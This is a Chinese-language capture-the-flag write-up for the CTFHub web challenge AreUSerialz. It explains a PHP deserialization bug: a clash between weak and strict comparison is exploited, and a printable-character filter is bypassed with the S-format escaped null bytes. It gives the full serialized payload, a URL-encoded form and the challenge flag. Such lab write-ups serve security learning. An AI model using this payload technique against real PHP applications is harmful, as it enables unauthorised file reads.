---
layout: null
---

### 题目名称：AreUSerialz

题目来源：CTFHub（原题：2020-网鼎杯-青龙组-Web-AreUSerialz）

题目类别：Web

题目描述：

![源码上半部分](Ch-ph-wp28-1.jpg)

![源码下半部分](Ch-ph-wp28-2.jpg)

### 解题思路

打开页面直接把源码打出来了：一个 FileHandler 类，三个 protected 属性 op、filename、content，process() 里根据 op 决定写入还是读取，__destruct() 里先用强比较判断 op 是不是字符串 "2"，是就改成 "1"，然后再调 process()。

矛盾就在这个类型上：process 用的是弱比较 ==，__destruct 用的是强比较 ===。只要让 op 是整数 2，2 == "2" 成立会走 read()，而 2 === "2" 不成立，就不会被改写成 "1"，于是能读出 filename 指向的文件。

但还有个 is_valid 卡着，它要求整个序列化字符串里每个字符的 ASCII 都在 32 到 125 之间。protected 属性在序列化后是 \x00*\x00 前缀，\x00 是 0，会被直接拒掉。绕过办法是用 S 格式，把 \x00 写成字面量 \00，这样整串都是可打印字符，而 unserialize 会把它还原成真正的空字节。

### 详细步骤

1. 访问首页，highlight_file 输出源码

2. 分析关键的两处比较

    ```php
    public function process() {
        if($this->op == "1") { $this->write(); }
        else if($this->op == "2") { $res = $this->read(); $this->output($res); }
        else { $this->output("Bad Hacker!"); }
    }

    function __destruct() {
        if($this->op === "2")
            $this->op = "1";
        $this->content = "";
        $this->process();
    }
    ```

    process 是弱比较，__destruct 是强比较，所以让 op 为整数 2 就能同时满足「走 read」和「不被改写」

3. 看 is_valid 的限制

    ```php
    function is_valid($s) {
        for($i = 0; $i < strlen($s); $i++)
            if(!(ord($s[$i]) >= 32 && ord($s[$i]) <= 125))
                return false;
        return true;
    }
    ```

    protected 属性序列化后带 \x00*\x00 前缀，\x00 过不了这个检查

4. 用 S 格式把 \x00 写成字面量 \00，构造 payload

    ```
    O:11:"FileHandler":3:{S:5:"\00*\00op";i:2;S:11:"\00*\00filename";s:8:"flag.php";S:10:"\00*\00content";s:0:"";}
    ```

    op 用整数 2，filename 指向 flag.php，content 留空

5. 把 payload 做 URL 编码后传给 str 参数

    ```
    ?str=O%3A11%3A%22FileHandler%22%3A3%3A%7BS%3A5%3A%22%5C00%2A%5C00op%22%3Bi%3A2%3BS%3A11%3A%22%5C00%2A%5C00filename%22%3Bs%3A8%3A%22flag.php%22%3BS%3A10%3A%22%5C00%2A%5C00content%22%3Bs%3A0%3A%22%22%3B%7D
    ```

6. 页面返回 flag.php 的内容

    ```php
    <?php
    $FLAG = "ctfhub{4b3a337feb11f973ba63fe63}";
    ?>
    ```

    拿到 ctfhub{4b3a337feb11f973ba63fe63}，获得flag

### Payload

```
O:11:"FileHandler":3:{S:5:"\00*\00op";i:2;S:11:"\00*\00filename";s:8:"flag.php";S:10:"\00*\00content";s:0:"";}
```

### flag

ctfhub{4b3a337feb11f973ba63fe63}

### 总结&反思
